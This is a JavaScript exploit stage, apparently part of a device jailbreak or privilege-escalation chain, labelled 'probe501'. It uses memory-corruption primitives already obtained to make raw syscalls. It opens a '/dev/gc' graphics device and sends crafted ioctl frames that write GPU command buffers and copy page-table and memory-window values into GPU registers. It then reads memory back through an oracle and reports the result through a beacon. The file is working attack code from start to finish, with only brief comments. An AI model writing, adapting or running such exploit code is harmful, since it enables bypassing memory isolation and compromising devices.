// probe501 — clone vmid0's context with the EXACT window end (0x0fbfffff).
// R1..R6 place IB (reads ring 0xf800044000 -> 0x226e)
// R7/R8 COPY 0x64de0005 -> 0x28ed (PT base; window empty)
// R9/R10 COPY 0x0fbfffff -> 0x292d (window end; last)
// R11 submit | R12 sleep | R13 READ
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133, SUBMIT = 0xc0108102;
const IB_LO = 0x00145000, IB_HI = 0x000000f8;
const SRC_LO = 0x00044000, SRC_HI = 0x000000f8;
const SCR_LO = 0x00146000, SCR_HI = 0x000000f8;
const IB = [0xc0044000, 0x00100002, SRC_LO, SRC_HI, 0x0100226e, 0x00000000];
let P = 0, F = 0, C = 0, ro = 0, ts = 0, fd = -1, submitBuf = 0, ibRec = 0;
let val = -1, subRet = -2, subErr = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function wrframe(value, lo, hi) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0xc0001000); write32(F + 0x3c, 0);
  write32(F + 0x04, 0xc0033700); write32(F + 0x08, 0x00000200);
  write32(F + 0x0c, lo); write32(F + 0x10, hi); write32(F + 0x14, value);
  write32(F + 0x18, 0xc0001000); write32(F + 0x1c, 0);
}
function copyreg(lo, hi, dst) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000); write32(F + 0x0c, 0x00100002);
  write32(F + 0x10, lo); write32(F + 0x14, hi); write32(F + 0x18, dst);
  write32(F + 0x1c, 0);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16); ts = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  write64(ts, 0n); write64(ts + 8, 50000000n);
  submitBuf = malloc(0x10); write32(submitBuf + 0, 0); write32(submitBuf + 4, 1);
  ibRec = malloc(0x10);
  write32(ibRec + 0, 0xc0023f00); write32(ibRec + 4, IB_LO); write32(ibRec + 8, IB_HI); write32(ibRec + 12, 6);
  write64(submitBuf + 8, BigInt(ibRec));
  globalThis.POC_ROUNDS = 15;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function oracle() { return Number((u64(ro) >> 8n) & 0xffffffffn); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, ER];
  if (R >= 1 && R <= 6) { const i = R - 1; wrframe(IB[i], IB_LO + i * 4, IB_HI); return [FR('w' + i), CL('x' + i), ER]; }
  if (R === 7) { wrframe(0x64de0005, SCR_LO, SCR_HI); return [FR('v1'), CL('y1'), ER]; }
  if (R === 8) { copyreg(SCR_LO, SCR_HI, 0x28ed); return [FR('pt'), CL('z1'), ER]; }
  if (R === 9) { wrframe(0x0fbfffff, SCR_LO, SCR_HI); return [FR('v2'), CL('y2'), ER]; }
  if (R === 10) { copyreg(SCR_LO, SCR_HI, 0x292d); return [FR('we'), CL('z2'), ER]; }
  if (R === 11) return [{ rax: 54, address: t.syscall_wrapper, args: [fd, SUBMIT, submitBuf], tag: 'sub' }, ER];
  if (R === 12) return [{ rax: 240, address: t.syscall_wrapper, args: [ts, 0], tag: 'sleep' }, ER];
  if (R === 13) return [RD('rp'), ER];
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { fd = n(v[1]); beacon('P501O', `fd=${fd}`); return false; }
  if (R === 11) {
    subRet = n(v[1]);
    try { const ep = BigInt.asIntN(64, v[2]); if (ep > 0n) subErr = read_uint32(read_memory(Number(ep), 4, 'P501E'), 0); } catch (e) {}
    return false;
  }
  if (R === 13) { val = oracle(); beacon('P501A', `post=0x${val.toString(16)}|sub=${subRet}/e${subErr}`); return false; }
  if (R === 14) { beacon('P501', `post=0x${val.toString(16)}|sub=${subRet}/e${subErr}|ok=${val === 0xc0023f00 ? 1 : 0}`); return false; }
  return false;
}
function poc_finish() {}
